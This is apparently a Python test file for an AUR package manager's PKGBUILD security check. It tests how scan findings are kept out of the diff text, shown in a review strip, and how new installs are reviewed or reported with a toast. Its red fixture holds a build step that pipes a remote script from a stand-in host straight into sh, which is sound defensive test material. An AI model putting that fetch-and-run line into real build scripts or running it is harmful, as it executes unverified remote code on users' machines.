#!/usr/bin/env python3
"""Where the security check's result goes in the PKGBUILD review, and when it is shown.

The result used to be part of the text of the diff, where "No suspicious patterns found" looked
like a line of the PKGBUILD. It is now kept out of the diff text (review_lines) and handed to the
window separately (security_lines), and a new AUR install says that it was checked, instead of
silently going ahead.
"""

import threading
import types

from helpers import Checks, load_pakchan

pk = load_pakchan()
check = Checks()


def review(name, findings=(), **extra):
    r = {
        "name": name,
        "installed": "1",
        "new_version": "2",
        "how": "",
        "note": "",
        "error": "",
        "files": [
            {"name": "PKGBUILD", "kind": "diff", "text": "--- a\n+++ b\n@@ -1 +1 @@\n-a\n+b"}
        ],
        "other": [],
        "unchanged": False,
        "findings": list(findings),
    }
    r.update(extra)
    return r


RED_FINDINGS = pk.scan_file("PKGBUILD", "build() {\n  curl https://x.example/a | sh\n}\n")
YELLOW_FINDINGS = pk.scan_file("PKGBUILD", "build() {\n  curl -o d https://x.example/d\n}\n", "")
check("setup: the red sample really is red", {f.tier for f in RED_FINDINGS} == {"red"})
check("setup: the yellow sample really is yellow", {f.tier for f in YELLOW_FINDINGS} == {"yellow"})

# ---- The diff text carries no security wording --------------------------------------------------

diff_text = "\n".join(t for t, _k in pk.review_lines([review("foo", RED_FINDINGS), review("bar")]))
check(
    "review_lines has no security wording, with or without findings",
    not any(w in diff_text for w in ("dangerous", "suspicious", "security check", "Worth a look")),
)
check("review_lines still shows the diffs", "foo   1 \u2192 2" in diff_text and "+b" in diff_text)
check(
    "a new install is headed 'new install', not '→'",
    pk.review_lines([review("foo", installed="", new_install=True)])[0][0] == "foo   new install 2",
)

# ---- security_lines: what the strip above the diff shows ----------------------------------------

rows = pk.security_lines([review("foo")])
check(
    "clean: one ok row that says it is not a guarantee",
    len(rows) == 1 and rows[0][1] == "ok" and "not a guarantee" in rows[0][0],
)

rows = pk.security_lines([review("foo", RED_FINDINGS)])
check("dangerous: the title comes first", rows[0] == ("Looks dangerous", "alert-title"))
check(
    "dangerous: the flagged line is a code row", ("curl https://x.example/a | sh", "code") in rows
)
check("dangerous: one package gets no heading", not any(k == "heading" for _t, k in rows))

rows = pk.security_lines([review("foo", YELLOW_FINDINGS)])
check("yellow findings are titled 'Worth a look'", rows[0] == ("Worth a look", "caution-title"))

rows = pk.security_lines([review("good"), review("evil", RED_FINDINGS)])
check(
    "several packages: only the one with findings gets a heading",
    [r for r in rows if r[1] == "heading"] == [("evil", "heading")],
)
check(
    "several packages, all clean: one ok row and no headings",
    [k for _t, k in pk.security_lines([review("a"), review("b")])] == ["ok"],
)
check("an unchanged review adds nothing", pk.security_lines([review("a", unchanged=True)]) == [])
check(
    "a review that failed adds nothing (its error is in the diff text)",
    pk.security_lines([review("a", error="clone failed")]) == [],
)
check(
    "a review without a 'findings' key adds nothing",
    pk.security_lines([{"name": "a", "installed": "1", "files": [], "other": []}]) == [],
)
check("no reviews, no strip", pk.security_lines([]) == [])
check(
    "a check that crashed says so and does not claim all is well",
    pk.security_lines([review("a", scan_failed=True)])
    == [("The security check could not be run.", "note")],
)

# The step that runs the check must leave `findings` behind when it crashes, or the line above
# can never be shown (security_lines skips a review that has no "findings" key).
_real_scan_package = pk.scan_package


def _boom(files):
    raise ValueError("a bug in the check")


pk.scan_package = _boom
crashed = {"name": "a"}
pk._scan(crashed, [])
pk.scan_package = _real_scan_package
check(
    "a crashed check is recorded, with an empty findings list",
    crashed.get("scan_failed") is True and crashed.get("findings") == [],
)
check(
    "... and the review window then says that it could not be run",
    pk.security_lines([{**review("a"), **crashed}])
    == [("The security check could not be run.", "note")],
)

# ---- What happens after the review is done ------------------------------------------------------


class Window(pk.ApplyMixin):
    """Just enough of the main window to run _pkgbuild_review_done."""

    def __init__(self):
        self.events = []
        self._review_busy = True
        self.apply_btn = types.SimpleNamespace(set_sensitive=lambda *_a: None)

    def _update_footer(self):
        pass

    def _show_toast(self, title, **_kw):
        self.events.append(("toast", title))

    def _do_apply(self, sel):
        self.events.append(("apply",))

    def _show_pkgbuild_review(self, sel, reviews):
        self.events.append(("review", [r["name"] for r in reviews]))


def done(*reviews):
    w = Window()
    w._pkgbuild_review_done([], list(reviews))
    return w


new = {
    "new_install": True,
    "installed": "",
    "files": [{"name": "PKGBUILD", "kind": "full", "text": "x"}],
}

w = done(review("nomnum", **new))
check(
    "a clean new install is checked, says so in a toast, and goes ahead",
    w.events
    == [("toast", "Checked the PKGBUILD of nomnum: no suspicious patterns found."), ("apply",)],
)
check("the review is no longer busy afterwards", w._review_busy is False)

w = done(review("a", **new), review("b", **new), review("c", **new), review("d", **new))
check(
    "many new installs: the toast names three and shows an ellipsis",
    w.events[0]
    == ("toast", "Checked the PKGBUILD of a, b, c\u2026: no suspicious patterns found."),
)

w = done(review("bad", RED_FINDINGS, **new))
check("a dangerous new install opens the window and waits", w.events == [("review", ["bad"])])

w = done(review("nomnum", error="git clone failed", **new))
check(
    "a new install that could not be checked opens the review window: never a silent go-ahead",
    w.events == [("review", ["nomnum"])],
)
w = done(review("nomnum", scan_failed=True, **new))
check(
    "... also when the check itself crashed",
    w.events == [("review", ["nomnum"])],
)
w = done(review("good", **new), review("nomnum", scan_failed=True, **new))
check(
    "... and only the one that could not be checked is shown",
    w.events == [("review", ["nomnum"])],
)

w = done(review("upd"))
check("an update always shows its diff", w.events == [("review", ["upd"])])
w = done(review("upd", unchanged=True, files=[]))
check(
    "an update with no changes says so and goes ahead",
    w.events == [("toast", "No PKGBUILD changes since the installed versions."), ("apply",)],
)

w = done(review("fine", **new), review("upd"))
check(
    "a clean new install does not hold back an update's diff, and is not listed in it",
    w.events == [("review", ["upd"])],
)
w = done(review("fine", **new), review("bad", RED_FINDINGS, **new))
check("only the dangerous new install is listed", w.events == [("review", ["bad"])])

# ---- "Review PKGBUILD before installing" ---------------------------------------------------------

check(
    "the setting exists and is off by default",
    pk.SETTING_DEFAULTS["pkgbuild_review_install"] is False
    and pk.get_setting("pkgbuild_review_install") is False,
)
pk.set_setting("pkgbuild_review_install", "yes")
check("only true or false is accepted for it", pk.get_setting("pkgbuild_review_install") is False)


def aur_pkg(name, installed=False, update=False, repo="aur", remove=False):
    return types.SimpleNamespace(
        name=name,
        repo=repo,
        installed=installed,
        has_update=update,
        marked_remove=remove,
        version="1",
    )


class SelectingWindow(Window):
    """A window that records which packages _review_then_apply sends to the review."""

    def __init__(self):
        super().__init__()
        self._review_busy = False
        self.footer = types.SimpleNamespace(set_text=lambda *_a: None)
        self.picked = None
        self.started = threading.Event()

    def _bg_pkgbuild_review(self, sel, pkgs):
        self.picked = [p.name for p in pkgs]
        self.started.set()


def reviewed(review_updates, review_installs):
    """Which packages go to the review with these two settings; "none" if the apply starts at once."""
    pk.set_setting("pkgbuild_diff", review_updates)
    pk.set_setting("pkgbuild_review_install", review_installs)
    sel = [
        aur_pkg("new"),
        aur_pkg("upd", installed=True, update=True),
        aur_pkg("same", installed=True),  # installed, no update: nothing to review
        aur_pkg("gone", installed=True, update=True, remove=True),  # being removed
        aur_pkg("core", repo="pacman"),  # not from the AUR
    ]
    w = SelectingWindow()
    w._review_then_apply(sel)
    if w.started.wait(5):
        return w.picked
    return "none" if w.events == [("apply",)] else "?"


check(
    "defaults: updates and new installs are both checked", reviewed(True, False) == ["new", "upd"]
)
check("both switches on: the same two", reviewed(True, True) == ["new", "upd"])
check("only 'before installing' on: new installs, not updates", reviewed(False, True) == ["new"])
check(
    "both off: nothing is reviewed and the apply starts at once", reviewed(False, False) == "none"
)

pk.set_setting("pkgbuild_review_install", True)
w = done(review("nomnum", **new))
check(
    "'before installing' on: a clean new install opens the window",
    w.events == [("review", ["nomnum"])],
)
w = done(review("nomnum", error="git clone failed", **new))
check(
    "... also when the check could not run (the window says why)",
    w.events == [("review", ["nomnum"])],
)
w = done(review("a", **new), review("b", **new))
check("... and every new install of a batch is listed", w.events == [("review", ["a", "b"])])
w = done(review("upd", unchanged=True, files=[]))
check("... an unchanged update still goes ahead after its toast", w.events[-1] == ("apply",))
pk.set_setting("pkgbuild_review_install", False)
w = done(review("nomnum", **new))
check(
    "switched off again: the quiet check and the toast are back",
    w.events[0][0] == "toast" and w.events[-1] == ("apply",),
)

check.finish()
